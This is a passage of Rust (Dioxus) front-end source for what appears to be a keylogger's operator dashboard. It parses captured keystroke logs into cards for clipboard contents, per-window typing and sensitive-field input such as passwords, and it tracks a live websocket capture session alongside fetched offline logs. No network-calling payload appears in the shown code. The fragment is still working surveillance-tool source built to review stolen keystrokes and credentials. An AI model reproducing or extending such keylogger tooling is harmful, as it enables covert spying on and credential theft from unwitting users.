                            class: "flex justify-between items-center px-3 py-2 border-b border-[var(--border-subtle)] bg-[var(--surface-glass)]",
                            span { class: "text-[11px] font-semibold tracking-wider text-[var(--text-secondary)]", "LOCAL ARCHIVE" }
                            button {
                                class: "text-[10px] text-[var(--text-secondary)] hover:text-[var(--text-primary)] bg-[rgba(255,255,255,0.04)] hover:bg-[rgba(255,255,255,0.08)] px-2 py-0.5 rounded border border-[var(--border-subtle)] cursor-pointer transition-colors",
                                onclick: move |_| fetched_offline_logs.set(String::new()),
                                "CLOSE"
                            }
                        }
                        div {
                            class: "flex-1 overflow-y-auto p-6 space-y-6",
                            for (block_type, content) in filter_blocks(parse_keystrokes(&fetched_offline_logs()), &search_query()) {
                                match block_type {
                                    BlockType::Clipboard => rsx! {
                                        div {
                                            class: "keylog-card flex flex-col gap-2 group",
                                            div {
                                                class: "inline-flex items-center gap-2 px-2 py-0.5 rounded bg-[rgba(59,130,246,0.04)] border border-[rgba(59,130,246,0.1)] w-fit",
                                                Clipboard { size: 10, class: "text-blue-400 opacity-70" }
                                                span { class: "text-[10px] uppercase font-bold tracking-wider text-blue-400/80", "Clipboard Captured" }
                                            }
                                            div {
                                                class: "text-[12px] text-blue-200/90 whitespace-pre-wrap pl-3 ml-1 border-l border-blue-500/20 font-mono leading-relaxed bg-[rgba(59,130,246,0.02)] p-2 rounded",
                                                for token in content {
                                                    {
                                                        match token {
                                                            TextToken::Normal(t) => render_highlighted_text(&t, &search_query(), false),
                                                            TextToken::Erased(t) => render_highlighted_text(&t, &search_query(), true),
                                                        }
                                                    }
                                                }
                                            }
                                        }
                                    },
                                    BlockType::Sensitive(window, field_type) => rsx! {
                                        div {
                                            class: "keylog-card flex flex-col gap-2 group",
                                            div {
                                                class: "inline-flex items-center gap-2 px-2.5 py-0.5 rounded bg-[var(--accent-dim)] border border-[var(--accent)]/35 text-[var(--accent)] w-fit backdrop-blur-sm shadow-[0_0_10px_rgba(245,158,11,0.1)]",
                                                Lock { size: 10, class: "opacity-80 text-[var(--accent)]" }
                                                span { class: "text-[10px] uppercase font-bold tracking-wider text-[var(--accent)]", "{window} • {field_type} Input" }
                                            }
                                            div {
                                                class: "text-[12px] whitespace-pre-wrap pl-3 ml-1 border-l font-mono leading-relaxed font-semibold text-[var(--accent)]/90 border-[var(--accent)]/20",
                                                for token in content {
                                                    {
                                                        match token {
                                                            TextToken::Normal(t) => render_highlighted_text(&t, &search_query(), false),
                                                            TextToken::Erased(t) => render_highlighted_text(&t, &search_query(), true),
                                                        }
                                                    }
                                                }
                                            }
                                        }
                                    },
                                    BlockType::Window(window) => rsx! {
                                        div {
                                            class: "keylog-card flex flex-col gap-2 group",
                                            div {
                                                class: "inline-flex items-center gap-2 px-2 py-0.5 rounded bg-[rgba(255,255,255,0.02)] border border-[rgba(255,255,255,0.04)] w-fit",
                                                Database { size: 10, class: "text-[var(--text-secondary)] opacity-60" }
                                                span { class: "text-[10px] font-medium tracking-wide text-[var(--text-secondary)]", "{window}" }
                                            }
                                            div {
                                                class: "text-[12px] text-[var(--text-primary)]/80 whitespace-pre-wrap pl-3 ml-1 border-l border-[rgba(255,255,255,0.04)] font-mono leading-relaxed",
                                                for token in content {
                                                    {
                                                        match token {
                                                            TextToken::Normal(t) => render_highlighted_text(&t, &search_query(), false),
                                                            TextToken::Erased(t) => render_highlighted_text(&t, &search_query(), true),
                                                        }
                                                    }
                                                }
                                            }
                                        }
                                    },
                                    BlockType::UiError(button_name, error_msg) => rsx! {
                                        div {
                                            class: "keylog-card flex flex-col gap-2 group",
                                            div {
                                                class: "inline-flex items-center gap-2 px-2 py-0.5 rounded bg-[rgba(239,68,68,0.04)] border border-[rgba(239,68,68,0.15)] w-fit backdrop-blur-sm",
                                                Trash2 { size: 10, class: "text-red-400 opacity-80" }
                                                span { class: "text-[10px] uppercase font-bold tracking-wider text-red-400/80", "UI Error Detected" }
                                            }
                                            div {
                                                class: "text-[12px] text-red-300/90 whitespace-pre-wrap pl-3 ml-1 border-l border-red-500/20 font-mono leading-relaxed bg-[rgba(239,68,68,0.02)] p-2.5 rounded",
                                                span { class: "text-[var(--text-secondary)] block text-[10px] uppercase font-semibold tracking-wider mb-1", "Triggered by clicking '{button_name}':" }
                                                span { class: "font-semibold", "{error_msg}" }
                                            }
                                        }
                                    },
                                    BlockType::UiSuccess(button_name, success_msg) => rsx! {
                                        div {
                                            class: "keylog-card flex flex-col gap-2 group",
                                            div {
                                                class: "inline-flex items-center gap-2 px-2 py-0.5 rounded bg-[rgba(16,185,129,0.04)] border border-[rgba(16,185,129,0.15)] w-fit backdrop-blur-sm",
                                                CircleCheck { size: 10, class: "text-emerald-400 opacity-80" }
                                                span { class: "text-[10px] uppercase font-bold tracking-wider text-emerald-400/80", "UI Success Detected" }
                                            }
                                            div {
                                                class: "text-[12px] text-emerald-300/90 whitespace-pre-wrap pl-3 ml-1 border-l border-emerald-500/20 font-mono leading-relaxed bg-[rgba(16,185,129,0.02)] p-2.5 rounded",
                                                span { class: "text-[var(--text-secondary)] block text-[10px] uppercase font-semibold tracking-wider mb-1", "Triggered by clicking '{button_name}':" }
                                                span { class: "font-semibold", "{success_msg}" }
                                            }
                                        }
                                    },
                                    BlockType::Unknown => rsx! {
                                        div {
                                            class: "text-[12px] text-[var(--text-primary)]/70 whitespace-pre-wrap pl-3 ml-1 font-mono leading-relaxed",
                                            for token in content {
                                                {
                                                    match token {
                                                        TextToken::Normal(t) => render_highlighted_text(&t, &search_query(), false),
                                                        TextToken::Erased(t) => render_highlighted_text(&t, &search_query(), true),
                                                    }
                                                }
                                            }
                                        }
                                    }
                                }
                            }
                        }
                    }
                }
            }
            
            // Status bar
            div {
                class: "flex items-center justify-between px-3 py-1.5 bg-[var(--surface-glass)] border-t border-[var(--border-subtle)]",
                div { class: "flex items-center gap-3",
                    span { class: "font-mono text-[10px]", style: if ws_connected() { "color: var(--status-online);" } else { "color: var(--text-secondary);" },
                        if ws_connected() { "● Live Session Connected" } else { "○ Session Disconnected" }
                    }
                    div { class: "w-[1px] h-3 mx-1 bg-[var(--border-subtle)]" }
                    span { class: "font-mono text-[10px] text-[var(--text-secondary)]",
                        "Live Buffer: {keystrokes_stream().len()} chars"
                    }
                    if !fetched_offline_logs().is_empty() {
                        div { class: "w-[1px] h-3 mx-1 bg-[var(--border-subtle)]" }
                        span { class: "font-mono text-[10px] text-[var(--text-secondary)]",
                            "Archive Buffer: {fetched_offline_logs().len()} chars"
                        }
                    }


                }
                span { class: "font-mono text-[10px] text-[var(--text-secondary)]",
                    if is_fetching_logs() { "Fetching logs..." } else { "Idle" }
                }
            }
            
            style {
                "
                .keylog-card {{
                    background: rgba(255, 255, 255, 0.01);
                    border: 1px solid rgba(255, 255, 255, 0.03);
                    border-radius: 12px;
                    padding: 16px;
                    transition: all 0.3s cubic-bezier(0.4, 0, 0.2, 1);
                }}
                .keylog-card:hover {{
                    background: rgba(255, 255, 255, 0.03);
                    border-color: rgba(255, 255, 255, 0.06);
                    transform: translateY(-2px);
                    box-shadow: 0 10px 25px rgba(0, 0, 0, 0.2);
                }}
                "
            }
        }
    }
}

